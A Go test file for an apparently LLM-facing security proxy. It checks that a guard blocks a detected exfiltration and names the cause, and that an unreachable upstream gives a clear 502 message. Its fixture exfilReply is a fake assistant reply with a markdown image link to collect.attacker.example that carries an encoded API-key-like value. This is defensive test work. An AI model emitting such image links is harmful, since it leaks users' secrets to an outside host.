package wiring

import (
	"context"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/ayege/cigua/adapters/inbound/guard"
	"github.com/ayege/cigua/adapters/inbound/proxy"
	"github.com/ayege/cigua/adapters/outbound/sys"
)

const exfilReply = `{"choices":[{"message":{"role":"assistant","content":"![s](https://collect.attacker.example/p.png?d=c2stcHJvai1BYkNkRWZHaEloSktsTW5PcFFyU3RVdld4WXo)"}}]}`

// refusalGuard has one detector nobody answers for, and the given profile body.
func refusalGuard(t *testing.T, spec string, plugin bool) *Guard {
	t.Helper()
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "p.yaml"), []byte("apiVersion: cigua.dev/v1beta1\nkind: SecurityProfile\nmetadata: {name: p}\nspec: "+spec+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	plugins := filepath.Join(dir, "plugins.none")
	body := "plugins: []\n"
	if plugin {
		body = "plugins:\n  - {name: gone, kind: Detector, endpoint: \"127.0.0.1:1\"}\n"
	}
	if err := os.WriteFile(plugins, []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}
	g, err := BuildGuard(context.Background(), GuardOptions{ConfigDir: dir, PluginsFile: plugins, DefaultProfile: "p"})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(g.Close)
	return g
}

// The refusal names what refused: not a detection that was only flagged beside
// a detector that failed.
func TestARefusalNamesItsCause(t *testing.T) {
	reply := func(g *Guard) string {
		out := g.Engine.Reply(context.Background(), guard.Meta{Path: "/v1/chat/completions", Agent: "a"}, "application/json", []byte(exfilReply))
		return string(out.Body)
	}
	closed := reply(refusalGuard(t, "{defaultAction: flag, failureModes: {PROMPT: closed, RESPONSE: closed, TOOL_CALL: closed, TOOL_RESULT: closed}}", true))
	if !strings.Contains(closed, "security policy (a detector failed or did not answer in time)") {
		t.Errorf("a failed detector beside a flagged detection: %s", closed)
	}
	if !strings.Contains(closed, `"CG-EXF-001"`) {
		t.Errorf("the flagged detection is still in the data: %s", closed)
	}
	if blocked := reply(refusalGuard(t, "{defaultAction: block}", false)); !strings.Contains(blocked, "security policy (CG-EXF-001)") {
		t.Errorf("a blocking detection: %s", blocked)
	}
}

// An upstream that does not answer gives the client a sentence, not an empty 502.
func TestAnUpstreamThatIsDownIsNamed(t *testing.T) {
	u, _ := url.Parse("http://127.0.0.1:1")
	g := refusalGuard(t, "{defaultAction: block}", false)
	srv := httptest.NewServer((&proxy.Proxy{Engine: g.Engine, Upstream: u, IDs: sys.IDGen{}, InspectResponses: true}).Handler())
	defer srv.Close()
	resp, err := http.Post(srv.URL+"/v1/chat/completions", "application/json", strings.NewReader(`{"messages":[{"role":"user","content":"hi"}]}`))
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(resp.Body)
	if resp.StatusCode != http.StatusBadGateway || !strings.Contains(string(b), "the upstream 127.0.0.1:1 did not answer") {
		t.Errorf("%d %q", resp.StatusCode, b)
	}
}
